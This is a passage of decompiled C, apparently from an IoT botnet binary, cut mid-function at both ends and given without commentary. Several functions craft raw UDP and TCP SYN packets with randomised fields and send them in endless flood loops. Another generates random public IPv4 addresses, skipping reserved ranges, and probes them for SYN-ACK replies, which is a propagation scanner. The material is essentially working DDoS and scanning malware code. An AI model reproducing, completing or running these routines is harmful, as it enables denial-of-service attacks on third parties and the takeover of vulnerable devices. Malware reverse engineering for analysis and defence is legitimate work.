        uVar9 = (uVar10 << 0x18 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                uVar10 >> 0x18) + (uVar9 >> *(sbyte *)(param_2 + 0x14));
        *(uint *)(param_2 + 4) =
             uVar9 * 0x1000000 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
             uVar9 >> 0x18;
      }
      iVar11 = iVar11 + 1;
      FUN_00037fa0(iVar8,param_2,0x10);
      param_2 = param_2 + 0x18;
    } while (iVar11 != param_1);
  }
  do {
    iVar11 = 0;
    uVar7 = *puVar5;
    piVar12 = (int *)(iVar6 + -4);
    puVar13 = puVar5;
    while( true ) {
      if (cVar1 != '\0') {
        FUN_0001c430(uVar7,uVar4);
      }
      piVar12 = piVar12 + 1;
      iVar11 = iVar11 + 1;
      FUN_00038424(*piVar12,uVar7,uVar4,0x4000);
      if (param_1 <= iVar11) break;
      puVar13 = puVar13 + 1;
      uVar7 = *puVar13;
    }
  } while( true );
}

// ---- FUN_0001473c @ 0001473c ----

void FUN_0001473c(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  undefined2 uVar4;
  undefined4 *puVar5;
  int iVar6;
  undefined4 uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int *piVar12;
  undefined4 *puVar13;
  ushort local_5c;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c;
  
  local_2c = *DAT_000149b4;
  puVar5 = (undefined4 *)FUN_000300c0(param_1,4,param_3,0);
  iVar6 = FUN_000300c0(param_1,4);
  uVar2 = FUN_00012dd8(param_3,param_4,7,0xffff);
  uVar3 = FUN_00012dd8(param_3,param_4,6,0xffff);
  uVar4 = FUN_00012dd8(param_3,param_4,0,0x5b2);
  cVar1 = FUN_00012dd8(param_3,param_4,1);
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  if (uVar3 == 0xffff) {
    local_5c = FUN_0001c3dc();
  }
  else {
    local_5c = uVar3 << 8 | uVar3 >> 8;
  }
  puVar13 = puVar5 + -1;
  if (param_1 != 0) {
    iVar11 = 0;
    piVar12 = (int *)(iVar6 + -4);
    do {
      thunk_FUN_0002257c();
      uVar7 = FUN_000300c0(0xffff,1);
      puVar13 = puVar13 + 1;
      *puVar13 = uVar7;
      uVar3 = uVar2 << 8 | uVar2 >> 8;
      if (uVar2 == 0xffff) {
        uVar3 = FUN_0001c3dc();
      }
      *(ushort *)(param_2 + 2) = uVar3;
      iVar8 = FUN_00038790(2,2,0);
      piVar12 = piVar12 + 1;
      *piVar12 = iVar8;
      if (iVar8 == -1) {
        if (local_2c == *DAT_000149b4) {
          return;
        }
        FUN_00038940();
      }
      local_3c = CONCAT22(local_5c,2);
      local_38 = 0;
      FUN_00037f80(iVar8,&local_3c,0x10);
      if (*(byte *)(param_2 + 0x14) < 0x20) {
        uVar10 = *(uint *)(param_2 + 0x10);
        uVar9 = FUN_0001c3dc();
        uVar9 = (uVar10 << 0x18 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                uVar10 >> 0x18) + (uVar9 >> *(sbyte *)(param_2 + 0x14));
        *(uint *)(param_2 + 4) =
             uVar9 * 0x1000000 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
             uVar9 >> 0x18;
      }
      iVar11 = iVar11 + 1;
      FUN_00037fa0(iVar8,param_2,0x10);
      param_2 = param_2 + 0x18;
    } while (iVar11 != param_1);
  }
  do {
    iVar11 = 0;
    uVar7 = *puVar5;
    piVar12 = (int *)(iVar6 + -4);
    puVar13 = puVar5;
    while( true ) {
      if (cVar1 != '\0') {
        FUN_0001c430(uVar7,uVar4);
      }
      piVar12 = piVar12 + 1;
      iVar11 = iVar11 + 1;
      FUN_00038424(*piVar12,uVar7,uVar4,0x4000);
      if (param_1 <= iVar11) break;
      puVar13 = puVar13 + 1;
      uVar7 = *puVar13;
    }
  } while( true );
}

// ---- FUN_000149b8 @ 000149b8 ----
void FUN_000149b8(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  int iVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  undefined1 *puVar20;
  uint uVar21;
  undefined4 uVar22;
  uint uVar23;
  int iVar24;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_00014f50;
  iVar14 = FUN_000300c0(param_1,4,param_3,0);
  uVar1 = FUN_00012dd8(param_3,param_4,2,0);
  uVar4 = FUN_00012dd8(param_3,param_4,3,0xffff);
  uVar2 = FUN_00012dd8(param_3,param_4,4,0x40);
  cVar3 = FUN_00012dd8(param_3,param_4,5,1);
  uVar5 = FUN_00012dd8(param_3,param_4,6,0xffff);
  uVar6 = FUN_00012dd8(param_3,param_4,7,0xffff);
  uVar15 = FUN_00012dd8(param_3,param_4,0x11,0xffff);
  iVar16 = FUN_00012dd8(param_3,param_4,0x12,0);
  uVar7 = FUN_00012dd8(param_3,param_4,0xb,0);
  uVar8 = FUN_00012dd8(param_3,param_4,0xc,0);
  uVar9 = FUN_00012dd8(param_3,param_4,0xd,0);
  uVar10 = FUN_00012dd8(param_3,param_4,0xe,0);
  uVar11 = FUN_00012dd8(param_3,param_4,0xf,0);
  uVar12 = FUN_00012dd8(param_3,param_4,0x10,0);
  iVar17 = FUN_00012e28(param_3,param_4,0x19,DAT_0009a6e8);
  iVar18 = FUN_00038790(2,3,6);
  if (iVar18 != -1) {
    local_30 = 1;
    iVar19 = FUN_000385e0(iVar18,0,3,&local_30,4);
    if (iVar19 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        do {
          thunk_FUN_0002257c();
          iVar19 = local_30;
          puVar20 = (undefined1 *)FUN_000300c0(0xffff,1);
          *puVar20 = 0x45;
          *(undefined2 *)(puVar20 + 2) = 0x3c00;
          if (cVar3 != '\0') {
            *(undefined2 *)(puVar20 + 6) = 0x40;
          }
          *(undefined1 **)(iVar14 + iVar19 * 4) = puVar20;
          puVar20[1] = uVar1;
          puVar20[8] = uVar2;
          *(int *)(puVar20 + 0xc) = iVar17;
          uVar22 = *(undefined4 *)(iVar19 * 0x18 + param_2 + 0x10);
          *(ushort *)(puVar20 + 0x14) = uVar5 << 8 | uVar5 >> 8;
          *(ushort *)(puVar20 + 0x16) = uVar6 << 8 | uVar6 >> 8;
          *(undefined4 *)(puVar20 + 0x10) = uVar22;
          *(uint *)(puVar20 + 0x18) = (uVar15 & 0xff) << 8 | uVar15 >> 8 & 0xff;
          *(ushort *)(puVar20 + 4) = uVar4 << 8 | uVar4 >> 8;
          *(ushort *)(puVar20 + 0x20) =
               (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 |
               (uVar9 & 1) << 0xb | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
               *(ushort *)(puVar20 + 0x20) & 0xc00f;
          puVar20[9] = 6;
          *(undefined2 *)(puVar20 + 0x28) = 0x402;
          uVar21 = FUN_0001c3dc();
          *(undefined4 *)(puVar20 + 0x2c) = 0xa080204;
          uVar21 = (uVar21 & 0xf) + 0x578;
          *(ushort *)(puVar20 + 0x2a) = (ushort)((uVar21 & 0xff) << 8) | (ushort)(uVar21 >> 8);
          uVar22 = FUN_0001c3dc();
          *(undefined4 *)(puVar20 + 0x30) = uVar22;
          local_30 = local_30 + 1;
          *(undefined4 *)(puVar20 + 0x38) = 0x6030301;
          *(undefined4 *)(puVar20 + 0x34) = 0;
        } while (local_30 < param_1);
      }
      do {
      } while (param_1 == 0);
      do {
        local_30 = 0;
        do {
          iVar19 = local_30 * 0x18 + param_2;
          iVar24 = *(int *)(iVar14 + local_30 * 4);
          if (*(byte *)(iVar19 + 0x14) < 0x20) {
            uVar23 = *(uint *)(iVar19 + 0x10);
            uVar21 = FUN_0001c3dc();
            uVar21 = (uVar23 << 0x18 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8 |
                     uVar23 >> 0x18) + (uVar21 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)(iVar24 + 0x10) =
                 uVar21 * 0x1000000 | (uVar21 >> 8 & 0xff) << 0x10 | (uVar21 >> 0x10 & 0xff) << 8 |
                 uVar21 >> 0x18;
          }
          if (iVar17 == -1) {
            uVar22 = FUN_0001c3dc();
            *(undefined4 *)(iVar24 + 0xc) = uVar22;
          }
          if (uVar4 == 0xffff) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 4) = uVar13;
          }
          if (uVar5 == 0xffff) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 0x14) = uVar13;
          }
          if (uVar6 == 0xffff) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 0x16) = uVar13;
          }
          if (uVar15 == 0xffff) {
            uVar22 = FUN_0001c3dc();
            *(undefined4 *)(iVar24 + 0x18) = uVar22;
          }
          if (iVar16 == 0xffff) {
            uVar22 = FUN_0001c3dc();
            *(undefined4 *)(iVar24 + 0x1c) = uVar22;
          }
          if ((uVar7 & 0xff) != 0) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 0x26) = uVar13;
          }
          *(undefined2 *)(iVar24 + 10) = 0;
          uVar13 = FUN_00012e74(iVar24,0x14);
          *(undefined2 *)(iVar24 + 10) = uVar13;
          *(undefined2 *)(iVar24 + 0x24) = 0;
          uVar13 = FUN_00012ed4(iVar24,iVar24 + 0x14,0x2800,0x28);
          *(undefined2 *)(iVar24 + 0x24) = uVar13;
          iVar19 = local_30 * 0x18 + param_2;
          *(undefined2 *)(iVar19 + 2) = *(undefined2 *)(iVar24 + 0x16);
          FUN_000384fc(iVar18,iVar24,0x3c,0x4000,iVar19,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < param_1);
      } while( true );
    }
    FUN_00035324(iVar18);
  }
  if (local_2c != *DAT_00014f50) {
    FUN_00038940();
  }
  return;
}

// ---- FUN_00014f54 @ 00014f54 ----

void FUN_00014f54(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  undefined2 uVar7;
  int iVar8;
  undefined4 uVar9;
  int iVar10;
  int iVar11;
  undefined1 *puVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int local_34;
  uint local_30;
  int local_2c;
  
  local_2c = *DAT_00015304;
  iVar8 = FUN_000300c0(param_1,4,param_3,0);
  uVar1 = FUN_00012dd8(param_3,param_4,2,0);
  uVar4 = FUN_00012dd8(param_3,param_4,3,0xffff);
  uVar2 = FUN_00012dd8(param_3,param_4,4,0x40);
  cVar3 = FUN_00012dd8(param_3,param_4,5,0);
  uVar5 = FUN_00012dd8(param_3,param_4,6,0xffff);
  uVar6 = FUN_00012dd8(param_3,param_4,7,0x6987);
  thunk_FUN_0001d850(0x4d);
  uVar9 = FUN_0001e5b0(0x4d,&local_30);
  iVar10 = FUN_00038790(2,3,0x11);
  if (iVar10 != -1) {
    local_34 = 1;
    iVar11 = FUN_000385e0(iVar10,0,3,&local_34,4);
    if (iVar11 != -1) {
      local_34 = 0;
      if (param_1 != 0) {
        do {
          iVar11 = local_34;
          puVar12 = (undefined1 *)FUN_000300c0(0x80,1);
          puVar12[1] = uVar1;
          *(ushort *)(puVar12 + 4) = uVar4 << 8 | uVar4 >> 8;
          puVar12[8] = uVar2;
          *(undefined1 **)(iVar8 + iVar11 * 4) = puVar12;
          *puVar12 = 0x45;
          uVar13 = (local_30 & 0xffff) + 0x20;
          uVar14 = (local_30 & 0xffff) + 0xc;
          *(ushort *)(puVar12 + 0x18) =
               (ushort)((uVar14 & 0xff) << 8) | (ushort)(uVar14 >> 8) & 0xff;
          *(ushort *)(puVar12 + 0x14) = uVar5 << 8 | uVar5 >> 8;
          *(ushort *)(puVar12 + 0x16) = uVar6 << 8 | uVar6 >> 8;
          *(ushort *)(puVar12 + 2) = (ushort)((uVar13 & 0xff) << 8) | (ushort)(uVar13 >> 8) & 0xff;
          if (cVar3 != '\0') {
            *(undefined2 *)(puVar12 + 6) = 0x40;
          }
          *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(iVar11 * 0x18 + param_2 + 0x10);
          *(undefined4 *)(puVar12 + 0xc) = DAT_0009a6e8;
          puVar12[9] = 0x11;
          *(undefined4 *)(puVar12 + 0x1c) = 0xffffffff;
          FUN_0001fc8c(puVar12 + 0x20,uVar9);
          local_34 = local_34 + 1;
        } while (local_34 < param_1);
      }
      do {
      } while (param_1 == 0);
      do {
        local_34 = 0;
        do {
          iVar15 = *(int *)(iVar8 + local_34 * 4);
          iVar11 = local_34 * 0x18 + param_2;
          if (*(byte *)(iVar11 + 0x14) < 0x20) {
            uVar14 = *(uint *)(iVar11 + 0x10);
            uVar13 = FUN_0001c3dc();
            uVar13 = (uVar14 << 0x18 | (uVar14 >> 8 & 0xff) << 0x10 | (uVar14 >> 0x10 & 0xff) << 8 |
                     uVar14 >> 0x18) + (uVar13 >> (uint)*(byte *)(local_34 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)(iVar15 + 0x10) =
                 uVar13 * 0x1000000 | (uVar13 >> 8 & 0xff) << 0x10 | (uVar13 >> 0x10 & 0xff) << 8 |
                 uVar13 >> 0x18;
          }
          if (uVar4 == 0xffff) {
            uVar7 = FUN_0001c3dc();
            *(undefined2 *)(iVar15 + 4) = uVar7;
          }
          if (uVar5 == 0xffff) {
            uVar7 = FUN_0001c3dc();
            *(undefined2 *)(iVar15 + 0x14) = uVar7;
          }
          if (uVar6 == 0xffff) {
            uVar7 = FUN_0001c3dc();
            *(undefined2 *)(iVar15 + 0x16) = uVar7;
          }
          *(undefined2 *)(iVar15 + 10) = 0;
          uVar7 = FUN_00012e74(iVar15,0x14);
          *(undefined2 *)(iVar15 + 10) = uVar7;
          *(undefined2 *)(iVar15 + 0x1a) = 0;
          uVar7 = FUN_00012ed4(iVar15,iVar15 + 0x14,*(undefined2 *)(iVar15 + 0x18),local_30 + 0xc);
          *(undefined2 *)(iVar15 + 0x1a) = uVar7;
          iVar11 = local_34 * 0x18 + param_2;
          *(undefined2 *)(iVar11 + 2) = *(undefined2 *)(iVar15 + 0x16);
          FUN_000384fc(iVar10,iVar15,local_30 + 0x20,0x4000,iVar11,0x10);
          local_34 = local_34 + 1;
        } while (local_34 < param_1);
      } while( true );
    }
    FUN_00035324(iVar10);
  }
  if (local_2c == *DAT_00015304) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00015308 @ 00015308 ----

void FUN_00015308(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  undefined2 uVar4;
  undefined4 *puVar5;
  int iVar6;
  undefined4 uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int *piVar12;
  undefined4 *puVar13;
  ushort local_5c;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c;
  
  local_2c = *DAT_0001557c;
  puVar5 = (undefined4 *)FUN_000300c0(param_1,4,param_3,0);
  iVar6 = FUN_000300c0(param_1,4);
  uVar2 = FUN_00012dd8(param_3,param_4,7,0xffff);
  uVar3 = FUN_00012dd8(param_3,param_4,6,0xffff);
  uVar4 = FUN_00012dd8(param_3,param_4,0,0x1000);
  cVar1 = FUN_00012dd8(param_3,param_4,1);
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  if (uVar3 == 0xffff) {
    local_5c = FUN_0001c3dc();
  }
  else {
    local_5c = uVar3 << 8 | uVar3 >> 8;
  }
  puVar13 = puVar5 + -1;
  if (param_1 != 0) {
    iVar11 = 0;
    piVar12 = (int *)(iVar6 + -4);
    do {
      uVar7 = FUN_000300c0(0xffff,1);
      puVar13 = puVar13 + 1;
      *puVar13 = uVar7;
      uVar3 = uVar2 << 8 | uVar2 >> 8;
      if (uVar2 == 0xffff) {
        uVar3 = FUN_0001c3dc();
      }
      *(ushort *)(param_2 + 2) = uVar3;
      iVar8 = FUN_00038790(2,2,0x11);
      piVar12 = piVar12 + 1;
      *piVar12 = iVar8;
      if (iVar8 == -1) {
        if (local_2c == *DAT_0001557c) {
          return;
        }
        FUN_00038940();
      }
      local_3c = CONCAT22(local_5c,2);
      local_38 = 0;
      FUN_00037f80(iVar8,&local_3c,0x10);
      if (*(byte *)(param_2 + 0x14) < 0x20) {
        uVar10 = *(uint *)(param_2 + 0x10);
        uVar9 = FUN_0001c3dc();
        uVar9 = (uVar10 << 0x18 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                uVar10 >> 0x18) + (uVar9 >> *(sbyte *)(param_2 + 0x14));
        *(uint *)(param_2 + 4) =
             uVar9 * 0x1000000 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
             uVar9 >> 0x18;
      }
      iVar11 = iVar11 + 1;
      FUN_00037fa0(iVar8,param_2,0x10);
      param_2 = param_2 + 0x18;
    } while (iVar11 != param_1);
  }
  do {
    iVar11 = 0;
    uVar7 = *puVar5;
    piVar12 = (int *)(iVar6 + -4);
    puVar13 = puVar5;
    while( true ) {
      if (cVar1 != '\0') {
        FUN_0001c430(uVar7,uVar4);
      }
      piVar12 = piVar12 + 1;
      iVar11 = iVar11 + 1;
      FUN_00038424(*piVar12,uVar7,uVar4,0x4000);
      if (param_1 <= iVar11) break;
      puVar13 = puVar13 + 1;
      uVar7 = *puVar13;
    }
  } while( true );
}

// ---- FUN_00015580 @ 00015580 ----

void FUN_00015580(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_00015684;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x438);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_0009757c;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 3U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 3U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_00015684) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00015688 @ 00015688 ----

void FUN_00015688(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_000156c0 @ 000156c0 ----
void FUN_000156c0(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  undefined4 *puVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  undefined4 *puVar6;
  int iVar7;
  byte *pbVar8;
  undefined4 uVar9;
  uint uVar10;
  uint *puVar11;
  byte *pbVar12;
  int *unaff_r6;
  uint uVar14;
  undefined *unaff_r7;
  uint unaff_r8;
  int *piVar15;
  uint *puVar16;
  undefined4 uVar17;
  uint unaff_r10;
  uint uVar18;
  uint local_754;
  uint local_750;
  undefined1 *local_74c;
  uint local_748;
  uint local_744;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  byte *pbVar13;
  
  local_2c = *DAT_00016228;
  local_734 = 0;
  DAT_000975ac = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_000975ac || DAT_000975ac == -1) {
    if (local_2c != *DAT_00016228) {
      FUN_00038940();
    }
    return;
  }
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_0009757c = FUN_000330ec(0);
  puVar2 = (undefined4 *)FUN_000300c0(0x100,0x658);
  puVar6 = puVar2 + 0x19600;
  DAT_0009a6e0 = puVar2;
  do {
    puVar2[2] = 0;
    *puVar2 = 0xffffffff;
    puVar2[0x195] = 0;
    puVar2 = puVar2 + 0x196;
  } while (puVar6 != puVar2);
  piVar15 = &DAT_000975a8;
  local_734 = 0x100;
  iVar3 = FUN_00038790(2,3,6);
  DAT_000975a8 = iVar3;
  if (iVar3 != -1) {
    uVar4 = FUN_000353dc(iVar3,3,0);
    FUN_000353dc(iVar3,4,uVar4 | 0x800);
    local_734 = 1;
    iVar3 = FUN_000385e0(DAT_000975a8,0,3,&local_734,4);
    if (iVar3 == 0) {
      do {
        uVar4 = FUN_0001c3dc();
        local_754 = uVar4 & 0xffff;
      } while (((uVar4 & 0xff) << 8 | uVar4 >> 8 & 0xff) < 0x400);
      unaff_r7 = &DAT_00096238;
      DAT_00097580 = 0x45;
      DAT_00097582 = 0x2800;
      DAT_00097584 = FUN_0001c3dc();
      unaff_r10 = 0x18409;
      DAT_00097594 = (undefined2)uVar4;
      DAT_000975a0 = DAT_000975a0 & 0xf | 0x50;
      DAT_00097588 = 0x640;
      DAT_00097596 = 0xb315;
      DAT_000975a2 = FUN_0001c3dc();
      DAT_000975a1 = DAT_000975a1 | 2;
      local_748 = 0x38e38e39;
      local_74c = &DAT_00097580;
      local_744 = 0x2000009d;
      goto LAB_000158dc;
    }
    FUN_00035324(DAT_000975a8);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar3 = DAT_0009a6e8;
      *(undefined2 *)(local_74c + 4) = uVar1;
      *(int *)(local_74c + 0xc) = iVar3;
      do {
        do {
          while( true ) {
            uVar4 = FUN_0001c3dc();
            FUN_000330ec(0);
            FUN_00022320();
            uVar14 = thunk_FUN_0002257c();
            uVar14 = *(uint *)(unaff_r7 +
                              uVar14 * 4 +
                              (uint)((ulonglong)uVar14 * (ulonglong)local_748 >> 0x21) * -0x24);
            uVar18 = uVar14 & 0xff;
            if (0x10 < uVar18) break;
            if ((unaff_r10 >> uVar18 & 1) == 0) {
              uVar10 = (uVar4 << 0x10) >> 0x18;
LAB_00015cdc:
              if (uVar10 < 0x40 || uVar18 != 100) {
                if (uVar18 != 0xa9 || uVar10 != 0xff) {
                  if (uVar10 < 0x12 || uVar18 != 0xc6) {
                    if (uVar18 < 0xe0) {
                      if (uVar18 < 0x38) {
                        if (uVar18 < 0x1a) {
                          if (0x10 < uVar18 - 6) goto LAB_00015d00;
                          uVar18 = 0x6008c0 >> uVar18;
                        }
                        else {
                          uVar18 = local_744 >> (uVar18 - 0x1a & 0xff);
                        }
                        if ((uVar18 & 1) == 0) goto LAB_00015d00;
                      }
                      else if (1 < (uVar18 + 0x2a & 0xff)) goto LAB_00015d00;
                    }
                  }
                  else if (0x13 < uVar10) goto LAB_00015d00;
                }
              }
              else if (0x7e < uVar10) goto LAB_00015d00;
            }
          }
        } while (((uVar18 == 0x38) || (uVar18 == 0x7f)) ||
                (uVar10 = (uVar4 << 0x10) >> 0x18, uVar18 == 0xc0 && uVar10 == 0xa8));
        if (uVar10 < 0x10 || uVar18 != 0xac) goto LAB_00015cdc;
      } while (uVar10 < 0x20);
LAB_00015d00:
      *(undefined2 *)(local_74c + 10) = 0;
      *(uint *)(local_74c + 0x10) =
           uVar4 & 0xff000000 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
           uVar14 & 0xff;
      uVar1 = FUN_00012e74(local_74c,0x14);
      iVar3 = DAT_0001622c;
      *(undefined2 *)(local_74c + 10) = uVar1;
      *(undefined4 *)(local_74c + 0x18) = *(undefined4 *)(local_74c + 0x10);
      *(undefined2 *)(local_74c + 0x24) = 0;
      *(undefined2 *)(local_74c + 0x16) = 0x5000;
      uVar1 = FUN_00012ed4(iVar3 + -0x14,iVar3,0x1400,0x14);
      *(undefined2 *)(local_74c + 0x24) = uVar1;
      local_694 = *(undefined4 *)(local_74c + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(local_74c + 0x16),2);
      FUN_000384fc(*unaff_r6,local_74c,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      piVar15 = unaff_r6;
      local_750 = unaff_r8;
    } while (local_734 < 0x400);
    do {
      iVar3 = 0;
      piVar5 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar5 = 0;
          uVar4 = FUN_00038344(*piVar15,auStack_618,0x5ea,0x4000,0,0);
          puVar2 = DAT_0009a6e0;
          if (((int)uVar4 < 1) || (*piVar5 == 0xb)) goto LAB_00015a10;
        } while ((((uVar4 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != -0x4ceb)) ||
                ((((local_602 != local_754 || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar4 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar4 * 0x1000000 | (uVar4 >> 8 & 0xff) << 0x10 | (uVar4 >> 0x10 & 0xff) << 8 |
                 uVar4 >> 0x18)))));
        if (0xff < iVar3) break;
        puVar6 = DAT_0009a6e0 + iVar3 * 0x196;
        while (puVar6[2] != 0) {
          iVar3 = iVar3 + 1;
          puVar6 = puVar6 + 0x196;
          if (iVar3 == 0x100) goto LAB_00015a10;
        }
        puVar6[3] = local_60c;
        *(undefined2 *)(puVar6 + 4) = 0xb315;
        FUN_00015580();
      }
LAB_00015a10:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar4 = 0;
      uVar14 = 0;
      local_734 = 0;
      do {
        puVar16 = puVar2 + local_734 * 0x196;
        uVar18 = puVar16[2];
        if (uVar18 != 0) {
          if (DAT_0009757c - puVar16[1] < 6) {
            uVar10 = uVar18;
            if (uVar18 != 1) {
              uVar10 = uVar18 - 3;
            }
            if (uVar10 == 0 || (uVar18 == 1 || uVar18 - 3 == 1)) {
              iVar3 = FUN_000387b0();
              uVar18 = *puVar16;
              if ((int)uVar4 < (int)uVar18) {
                uVar4 = uVar18;
              }
              (&local_698)[iVar3] = (&local_698)[iVar3] | 1 << (uVar18 & 0x1f);
            }
            else {
              iVar3 = FUN_000387b0();
              uVar18 = *puVar16;
              if ((int)uVar14 < (int)uVar18) {
                uVar14 = uVar18;
              }
              auStack_718[iVar3] = auStack_718[iVar3] | 1 << (uVar18 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar2[local_734 * 0x196]);
            *puVar16 = 0xffffffff;
            puVar16[2] = 0;
            FUN_0002f648(puVar16[0x114]);
            puVar16[0x195] = 0;
            FUN_0001fcb0(puVar16 + 6,0x438);
          }
        }
        local_734 = local_734 + 1;
        puVar2 = DAT_0009a6e0;
      } while (local_734 < 0x100);
      if ((int)uVar4 <= (int)uVar14) {
        uVar4 = uVar14;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar4 + 1,auStack_718,&local_698,0,&local_728);
      DAT_0009757c = FUN_000330ec(0);
      local_734 = 0;
      do {
        iVar3 = local_734;
        puVar2 = DAT_0009a6e0;
        puVar16 = DAT_0009a6e0 + local_734 * 0x196;
        if (DAT_0009a6e0[local_734 * 0x196] != -1) {
          iVar7 = FUN_000387b0();
          uVar4 = puVar2[iVar3 * 0x196];
          if (((&local_698)[iVar7] & 1 << (uVar4 & 0x1f)) == 0) {
LAB_00015bd8:
            iVar7 = FUN_000387b0(uVar4);
            uVar4 = puVar2[iVar3 * 0x196];
            if (((auStack_718[iVar7] & 1 << (uVar4 & 0x1f)) != 0) && (puVar16[2] != 0)) {
              puVar11 = puVar16 + 6;
              do {
                FUN_00035324(uVar4);
                if (puVar16[5] == 0x438) {
                  FUN_000317c0(puVar11,puVar16 + 0x16,0x3f8);
                  puVar16[5] = 0x3f8;
                }
                *piVar5 = 0;
                iVar7 = FUN_00015688(*puVar16,(int)puVar11 + puVar16[5],0x438 - puVar16[5],0x4000);
                if (iVar7 == 0) {
                  *piVar5 = 0x68;
LAB_00015f58:
                  if (puVar16[2] != 3) {
                    FUN_00035324(*puVar16);
                    uVar4 = puVar16[0x114];
                    puVar2[iVar3 * 0x196] = 0xffffffff;
